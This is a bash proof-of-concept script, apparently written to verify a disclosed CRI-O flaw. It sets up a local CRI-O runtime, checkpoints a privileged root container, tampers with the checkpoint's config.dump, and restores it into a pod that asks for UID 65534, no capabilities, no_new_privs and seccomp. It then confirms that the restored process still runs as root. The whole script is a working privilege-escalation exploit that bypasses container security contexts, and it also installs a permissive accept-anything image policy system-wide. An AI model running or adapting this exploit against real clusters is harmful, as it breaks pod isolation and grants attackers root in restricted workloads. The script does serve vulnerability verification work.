#!/usr/bin/env bash

set -euo pipefail

readonly CRIO_SOURCE=/src/cri-o
readonly TEST_ROOT=/var/tmp/sg-2026-0043-poc
readonly CRIO_ROOT="$TEST_ROOT/crio"
readonly CRIO_SOCKET="$CRIO_ROOT/crio.sock"
readonly CRIO_CONFIG="$CRIO_ROOT/crio.conf"
readonly CRIO_DROPINS="$CRIO_ROOT/crio.conf.d"
readonly CRIO_LOG="$CRIO_ROOT/crio.log"
readonly SOURCE_POD_CONFIG="$TEST_ROOT/source-pod.json"
readonly DESTINATION_POD_CONFIG="$TEST_ROOT/destination-pod.json"
readonly SOURCE_CONTAINER_CONFIG="$TEST_ROOT/source-container.json"
readonly DESTINATION_CONTAINER_CONFIG="$TEST_ROOT/destination-container.json"
readonly CHECKPOINT_ARCHIVE="$TEST_ROOT/root-checkpoint.tar"
readonly PAUSE_IMAGE=registry.k8s.io/pause@sha256:278fb9dbcca9518083ad1e11276933a2e96f23de604a3a08cc3c80002767d24c
readonly WORKLOAD_IMAGE=docker.io/library/busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662
RUN_ID=$(tr -d '\n' </proc/sys/kernel/random/uuid)
readonly RUN_ID
readonly CGROUP_PARENT="/sg-2026-0043-poc-$RUN_ID"

crio_pid=

fail() {
    printf '[FAIL] %s\n' "$*" >&2
    exit 1
}

cri() {
    crictl --runtime-endpoint "unix://$CRIO_SOCKET" --image-endpoint "unix://$CRIO_SOCKET" "$@"
}

stop_crio() {
    if [[ -n "$crio_pid" ]]; then
        kill "$crio_pid" >/dev/null 2>&1 || true
        wait "$crio_pid" >/dev/null 2>&1 || true
        crio_pid=
    fi
}

cleanup_resources() {
    local cleanup_failed=0
    local output=
    if [[ -S "$CRIO_SOCKET" ]]; then
        if ! output=$(cri rm -a -f 2>&1); then
            printf '[WARN] container cleanup: %s\n' "$output" >&2
            cleanup_failed=1
        fi
        if ! output=$(cri rmp -a -f 2>&1); then
            printf '[WARN] sandbox cleanup: %s\n' "$output" >&2
            cleanup_failed=1
        fi
    fi
    stop_crio
    local cgroup_root="/sys/fs/cgroup$CGROUP_PARENT"
    if [[ -d "$cgroup_root" ]]; then
        while IFS= read -r -d '' child; do
            if ! rmdir "$child" >/dev/null 2>&1; then
                printf '[WARN] child cgroup cleanup: %s\n' "$child" >&2
                cleanup_failed=1
            fi
        done < <(find "$cgroup_root" -mindepth 1 -depth -type d -print0)
        if ! rmdir "$cgroup_root" >/dev/null 2>&1; then
            printf '[WARN] cgroup cleanup: %s\n' "$CGROUP_PARENT" >&2
            cleanup_failed=1
        fi
    fi
    return "$cleanup_failed"
}

cleanup() {
    local exit_status=$?
    trap - EXIT INT TERM
    if ! cleanup_resources; then
        printf '[WARN] cleanup did not remove every verifier resource\n' >&2
        if ((exit_status == 0)); then
            exit_status=1
        fi
    fi
    exit "$exit_status"
}
trap cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM

prepare_crio() {
    rm -rf "$TEST_ROOT"
    mkdir -p \
        "$CRIO_DROPINS" \
        "$CRIO_ROOT/attach" \
        "$CRIO_ROOT/exits" \
        "$CRIO_ROOT/hooks" \
        "$CRIO_ROOT/cni" \
        "$CRIO_ROOT/storage" \
        "$CRIO_ROOT/runroot"

    cat >"$CRIO_ROOT/policy.json" <<'POLICY'
{
  "default": [
    { "type": "insecureAcceptAnything" }
  ]
}
POLICY
    mkdir -p /etc/containers
    cp "$CRIO_ROOT/policy.json" /etc/containers/policy.json

    cat >/etc/crictl.yaml <<EOF
runtime-endpoint: unix://$CRIO_SOCKET
image-endpoint: unix://$CRIO_SOCKET
timeout: 60
debug: false
EOF

    "$CRIO_SOURCE/bin/crio" config --default >"$CRIO_CONFIG" 2>"$CRIO_ROOT/config.log"

    cat >"$CRIO_DROPINS/00-sg-2026-0043.conf" <<EOF
[crio.runtime]
cgroup_manager = "cgroupfs"
conmon = "/usr/bin/conmon"
default_runtime = "runc"
drop_infra_ctr = false
enable_criu_support = true
hooks_dir = ["$CRIO_ROOT/hooks"]
pause_image = "$PAUSE_IMAGE"
pinns_path = "$CRIO_SOURCE/bin/pinns"
seccomp_profile = "$CRIO_SOURCE/vendor/go.podman.io/common/pkg/seccomp/seccomp.json"

[crio.runtime.runtimes.runc]
runtime_path = "/usr/sbin/runc"
runtime_type = "oci"

[crio.network]
network_dir = "$CRIO_ROOT/cni"
plugin_dirs = ["/usr/lib/cni", "/opt/cni/bin"]
EOF
}

start_crio() {
    rm -f "$CRIO_SOCKET"
    "$CRIO_SOURCE/bin/crio" \
        --listen "$CRIO_SOCKET" \
        --container-attach-socket-dir "$CRIO_ROOT/attach" \
        --container-exits-dir "$CRIO_ROOT/exits" \
        --root "$CRIO_ROOT/storage" \
        --runroot "$CRIO_ROOT/runroot" \
        --storage-driver vfs \
        --config "$CRIO_CONFIG" \
        --config-dir "$CRIO_DROPINS" \
        --log-level info \
        >"$CRIO_LOG" 2>&1 &
    crio_pid=$!

    for _ in $(seq 1 90); do
        if cri info >/dev/null 2>&1; then
            return 0
        fi
        if ! kill -0 "$crio_pid" >/dev/null 2>&1; then
            sed -n '1,240p' "$CRIO_LOG" >&2
            fail "CRI-O exited during startup"
        fi
        sleep 1
    done

    sed -n '1,240p' "$CRIO_LOG" >&2
    fail "CRI-O did not become ready"
}

write_configs() {
    cat >"$SOURCE_POD_CONFIG" <<EOF
{
  "metadata": {
    "name": "sg-2026-0043-source",
    "uid": "sg-2026-0043-source",
    "namespace": "default",
    "attempt": 1
  },
  "hostname": "sg-2026-0043-source",
  "log_directory": "$CRIO_ROOT/logs/source",
  "linux": {
    "cgroup_parent": "$CGROUP_PARENT",
    "security_context": {
      "privileged": true,
      "namespace_options": { "network": 2, "pid": 1, "ipc": 0 }
    }
  }
}
EOF

    cat >"$DESTINATION_POD_CONFIG" <<EOF
{
  "metadata": {
    "name": "sg-2026-0043-destination",
    "uid": "sg-2026-0043-destination",
    "namespace": "default",
    "attempt": 1
  },
  "hostname": "sg-2026-0043-destination",
  "log_directory": "$CRIO_ROOT/logs/destination",
  "linux": {
    "cgroup_parent": "$CGROUP_PARENT",
    "security_context": {
      "namespace_options": { "network": 2, "pid": 1, "ipc": 0 }
    }
  }
}
EOF

    cat >"$SOURCE_CONTAINER_CONFIG" <<EOF
{
  "metadata": { "name": "checkpoint-source", "attempt": 1 },
  "image": { "image": "$WORKLOAD_IMAGE", "user_specified_image": "$WORKLOAD_IMAGE" },
  "command": ["/sg0043-restored-state"],
  "mounts": [
    {
      "container_path": "/sg0043-restored-state",
      "host_path": "/usr/local/bin/sg0043-restored-state",
      "readonly": true
    }
  ],
  "log_path": "source.log",
  "linux": {
    "security_context": {
      "privileged": true,
      "run_as_user": { "value": 0 },
      "run_as_group": { "value": 0 }
    }
  }
}
EOF

    cat >"$DESTINATION_CONTAINER_CONFIG" <<EOF
{
  "metadata": { "name": "restricted-destination", "attempt": 1 },
  "image": { "image": "$CHECKPOINT_ARCHIVE", "user_specified_image": "$CHECKPOINT_ARCHIVE" },
  "mounts": [
    {
      "container_path": "/sg0043-restored-state",
      "host_path": "/usr/local/bin/sg0043-restored-state",
      "readonly": true
    }
  ],
  "log_path": "destination.log",
  "linux": {
    "security_context": {
      "privileged": false,
      "run_as_user": { "value": 65534 },
      "run_as_group": { "value": 65534 },
      "no_new_privs": true,
      "capabilities": { "drop_capabilities": ["ALL"] },
      "seccomp": { "profile_type": 0 }
    }
  }
}
EOF
}

wait_for_actual_status() {
    local container_id=$1
    local output=
    for _ in $(seq 1 100); do
        output=$(cri logs "$container_id" 2>&1 || true)
        if grep -q '^SG0043_ACTUAL_END$' <<<"$output"; then
            printf '%s\n' "$output"
            return 0
        fi
        sleep 0.1
    done
    return 1
}

wait_for_running() {
    local container_id=$1
    local state=
    for _ in $(seq 1 100); do
        state=$(cri inspect "$container_id" | jq -r '.status.state')
        if [[ "$state" == CONTAINER_RUNNING ]]; then
            return 0
        fi
        sleep 0.1
    done
    printf '[!] final container state: %s\n' "$state" >&2
    tail -160 "$CRIO_LOG" >&2
    return 1
}

craft_checkpoint() {
    local archive=$1
    local work
    work=$(mktemp -d "$TEST_ROOT/checkpoint.XXXXXX")
    tar -xf "$archive" -C "$work"
    jq '.rootfsImageRef = ""' "$work/config.dump" >"$work/config.dump.new"
    mv "$work/config.dump.new" "$work/config.dump"
    tar -C "$work" -cf "$archive" .
    rm -rf "$work"
}

printf '[*] CVE-2026-92574 security-context bypass PoC\n'
printf '[*] CRI-O commit: %s\n' "$(git -C "$CRIO_SOURCE" rev-parse HEAD)"
printf '[*] runc: %s\n' "$(runc --version | head -1)"
printf '[*] CRIU: %s\n' "$(criu --version | head -1)"
printf '[*] Kernel: %s\n' "$(uname -r)"

prepare_crio
write_configs
start_crio

cri pull "$PAUSE_IMAGE" >/dev/null
cri pull "$WORKLOAD_IMAGE" >/dev/null

source_pod_id=$(cri runp "$SOURCE_POD_CONFIG")
source_container_id=$(cri create "$source_pod_id" "$SOURCE_CONTAINER_CONFIG" "$SOURCE_POD_CONFIG")
cri start "$source_container_id" >/dev/null
cri checkpoint --export "$CHECKPOINT_ARCHIVE" "$source_container_id" >/dev/null
[[ -s "$CHECKPOINT_ARCHIVE" ]] || fail "checkpoint archive was not created"
craft_checkpoint "$CHECKPOINT_ARCHIVE"
printf '[+] malicious checkpoint created from a privileged UID 0 process\n'

cri rm -f "$source_container_id" >/dev/null
cri rmp -f "$source_pod_id" >/dev/null

destination_pod_id=$(cri runp "$DESTINATION_POD_CONFIG")
destination_container_id=$(cri create \
    "$destination_pod_id" \
    "$DESTINATION_CONTAINER_CONFIG" \
    "$DESTINATION_POD_CONFIG")
cri start "$destination_container_id" >/dev/null
wait_for_running "$destination_container_id" \
    || fail "restored destination process did not enter running state"

restored=$(cri inspect "$destination_container_id" | jq -r '.info.restored')
[[ "$restored" == true ]] || fail "destination container was not restored from the checkpoint"

requested_uid=$(cri inspect "$destination_container_id" | jq -r '.info.runtimeSpec.process.user.uid')
requested_nnp=$(cri inspect "$destination_container_id" | jq -r '.info.runtimeSpec.process.noNewPrivileges')
requested_cap_count=$(cri inspect "$destination_container_id" | jq \
    '[.info.runtimeSpec.process.capabilities | (.bounding // [])[], (.effective // [])[], (.inheritable // [])[], (.permitted // [])[], (.ambient // [])[]] | length')
requested_seccomp=$(cri inspect "$destination_container_id" | jq -r \
    '.info.runtimeSpec.linux.seccomp.defaultAction // "missing"')
[[ "$requested_uid" == 65534 ]] || fail "runtime spec does not contain requested UID 65534"
[[ "$requested_nnp" == true ]] || fail "runtime spec does not contain no_new_privileges=true"
[[ "$requested_cap_count" == 0 ]] || fail "runtime spec still contains capabilities"
if [[ "$requested_seccomp" == missing ]]; then
    cri inspect "$destination_container_id" | jq \
        '{linux: .info.runtimeSpec.linux, securityContext: .info.runtimeSpec.process}' >&2
    grep -i seccomp "$CRIO_LOG" >&2 || true
    fail "runtime spec does not contain a seccomp filter"
fi

if ! cri exec --sync "$destination_container_id" /bin/sh -c 'touch /tmp/sg0043-go' >/dev/null; then
    cri logs "$destination_container_id" >&2 || true
    cri inspect "$destination_container_id" | jq '{status, info: {restored: .info.restored, pid: .info.pid}}' >&2 || true
    tail -200 "$CRIO_LOG" >&2
    fail "could not signal the restored process"
fi
actual_status=$(wait_for_actual_status "$destination_container_id") \
    || fail "restored process did not report its actual credentials"

actual_uid=$(awk '/^Uid:/ { print $2; exit }' <<<"$actual_status")
actual_nnp=$(awk '/^NoNewPrivs:/ { print $2; exit }' <<<"$actual_status")
[[ "$actual_uid" == 0 ]] || fail "expected restored UID 0, got $actual_uid"
[[ "$actual_nnp" == 0 ]] || fail "expected restored NoNewPrivs 0, got $actual_nnp"

printf '\n=== Destination CRI request reflected in OCI spec ===\n'
printf 'requested uid: %s\n' "$requested_uid"
printf 'requested no_new_privileges: %s\n' "$requested_nnp"
printf 'requested capability entries: %s (drop ALL)\n' "$requested_cap_count"
printf 'requested seccomp default action: %s (RuntimeDefault)\n' "$requested_seccomp"

printf '\n=== Restored process state from /proc/self/status ===\n'
sed -n '/^SG0043_ACTUAL_BEGIN$/,/^SG0043_ACTUAL_END$/p' <<<"$actual_status" \
    | sed '/^SG0043_ACTUAL_/d'

if ! cleanup_resources; then
    trap - EXIT INT TERM
    fail "cleanup did not remove every verifier resource"
fi
trap - EXIT INT TERM
printf '\n[PASS] restored UID 0 bypassed the destination runAsUser=65534 policy\n'
